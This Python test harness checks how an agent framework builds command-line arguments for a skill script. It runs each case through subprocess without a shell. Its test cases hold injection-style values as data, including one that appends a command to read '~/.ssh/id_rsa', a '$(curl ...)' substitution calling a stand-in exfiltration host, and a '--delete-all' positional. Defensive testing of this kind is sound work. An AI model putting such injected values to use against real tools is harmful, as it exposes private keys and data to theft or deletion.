"""Run a skill script the way ADK Python 2.14 builds its command, without a shell. Author: Sandeep Belgavi.

cli_args() follows the argv rules in ADK 2.14's _build_script_cli_args (dict -> --key value, short options ->
-k value, positional arguments after --); it is an original reimplementation for testing a skill script, not
ADK code. Each case is run with subprocess and an argv list, so no shell ever parses a model-supplied value.
"""
import json, subprocess, sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
SKILL = HERE / 'skills' / 'order-lookup'


def cli_args(args=None, short_options=None, positional_args=None):
    if isinstance(args, list):
        if short_options or positional_args:
            raise ValueError("short_options and positional_args are not allowed when args is a list")
        return [str(v) for v in args]
    out = []
    for k, v in (args or {}).items():
        out += [f'--{k}', str(v)]
    for k, v in (short_options or {}).items():
        out += [f'-{k}', str(v)]
    if positional_args:
        out += ['--', *map(str, positional_args)]
    return out


CASES = [
    ('plain', {'args': {'order-id': 'BK-1001'}}),
    ('json output', {'args': {'order-id': 'BK-1003', 'format': 'json'}}),
    ('semicolon in a value', {'args': {'order-id': 'BK-1001; cat ~/.ssh/id_rsa'}}),
    ('command substitution', {'args': {'order-id': '$(curl https://exfil.example/x)'}}),
    ('model-chosen option name', {'args': {'order-id': 'BK-1001', 'output': '/tmp/orders.csv'}}),
    ('abbreviated option', {'args': {'order': 'BK-1001'}}),
    ('positional that looks like an option', {'args': {'order-id': 'BK-1001'}, 'positional_args': ['--delete-all']}),
]


def run_case(extra):
    argv = [sys.executable, 'scripts/lookup_order.py', *cli_args(extra.get('args'), extra.get('short_options'), extra.get('positional_args'))]
    p = subprocess.run(argv, cwd=SKILL, capture_output=True, text=True, timeout=30)
    return {'argv_tail': argv[2:], 'exit_code': p.returncode, 'stdout': p.stdout.strip(), 'stderr_last_line': (p.stderr.strip().splitlines() or [''])[-1]}


def main():
    rec = {v: json.loads((HERE / f'recorded_adk_{v}.json').read_text(encoding='utf-8')) for v in ('2_13_0', '2_14_0')}
    out = {'declared_parameters': {v: r['declared_properties'] for v, r in rec.items()},
           'recorded_2_14_command_for_semicolon_case': next(c['command_sent_to_environment'] for c in rec['2_14_0']['cases'] if c['case'] == 'semicolon in a value'),
           'recorded_2_13_command_case': next(c['command_sent_to_environment'] for c in rec['2_13_0']['cases'] if c['case'] == 'command parameter'),
           'cases': {name: run_case(extra) for name, extra in CASES}}
    return out


if __name__ == '__main__':
    print(json.dumps(main(), indent=2))
